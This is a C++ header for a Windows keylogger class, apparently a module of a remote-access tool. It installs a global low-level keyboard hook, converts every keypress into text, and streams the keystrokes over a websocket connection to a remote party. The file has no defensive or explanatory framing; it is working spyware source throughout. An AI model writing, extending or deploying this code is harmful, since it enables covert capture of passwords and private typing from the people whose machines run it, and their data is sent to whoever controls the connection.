#pragma once    
#include <boost/beast/websocket.hpp>
#include <boost/asio.hpp>
#include <atomic>
#include <windows.h>
#include <string>

class KeyLogger {
    std::shared_ptr<boost::beast::websocket::stream<boost::asio::ip::tcp::socket>> m_ws;
    std::atomic<bool> m_running;

    HHOOK m_hook;
    static KeyLogger* instance;
public:
    KeyLogger(std::shared_ptr<boost::beast::websocket::stream<boost::asio::ip::tcp::socket>> ws) : 
        m_ws(ws), m_running(true), m_hook(nullptr) { instance = this; }
    ~KeyLogger() { 
        instance = nullptr; 
        stop();
    }
public:
    void send(uint8_t* data, size_t size) {
        m_ws->binary(false);
        m_ws->write(boost::asio::buffer(data, size));
    }
    static void log_keystroke(int key) {
        std::string tmp;
        if (key == VK_BACK) 														    tmp = "[BACKSPACE]";
            else if (key == VK_RETURN) 													tmp = "[ENTER]";
            else if (key == VK_SPACE) 													tmp = "[SPACE]";
            else if (key == VK_TAB)														tmp = "[TAB]";
            else if (key == VK_SHIFT || key == VK_LSHIFT || key == VK_RSHIFT) 			tmp = "[SHIFT]";
            else if (key == VK_CONTROL || key == VK_LCONTROL || key == VK_RCONTROL)		tmp = "[CTRL]";
            else if (key == VK_MENU || key == VK_LMENU || key == VK_RMENU)				tmp = "[ALT]";
            else if (key == VK_ESCAPE) 													tmp = "[ESC]";
            else if (key == VK_OEM_PERIOD)												tmp = ".";
            else if (key >= 'A' && key <= 'Z') 											tmp = char(key);
            else if (key >= '0' && key <= '9') 											tmp = char(key);
            else																		tmp = "[" + std::to_string(key) + "]";
        
        instance->send((uint8_t*)tmp.c_str(), tmp.size());
    }
    static LRESULT CALLBACK keyboard_proc(int nCode, WPARAM wParam, LPARAM lParam) {
        if (instance && nCode >= 0 && wParam == WM_KEYDOWN) {
            KBDLLHOOKSTRUCT* pKeyboard = (KBDLLHOOKSTRUCT*)lParam;
            int key = pKeyboard->vkCode;
            instance->log_keystroke(key);
        }
        return CallNextHookEx(NULL, nCode, wParam, lParam);
    }
    void run() {
        m_hook = SetWindowsHookEx(WH_KEYBOARD_LL, keyboard_proc, NULL, 0);
        MSG msg;
        while (m_running) {
            while (PeekMessage(&msg, NULL, 0, 0, PM_REMOVE)) {
                TranslateMessage(&msg);
                DispatchMessage(&msg);
            }
        }
        m_ws->write(boost::asio::buffer("sended"));
        m_running  = true;
    }
    void stop() {
        m_running = false; 
    }
};

KeyLogger* KeyLogger::instance = nullptr;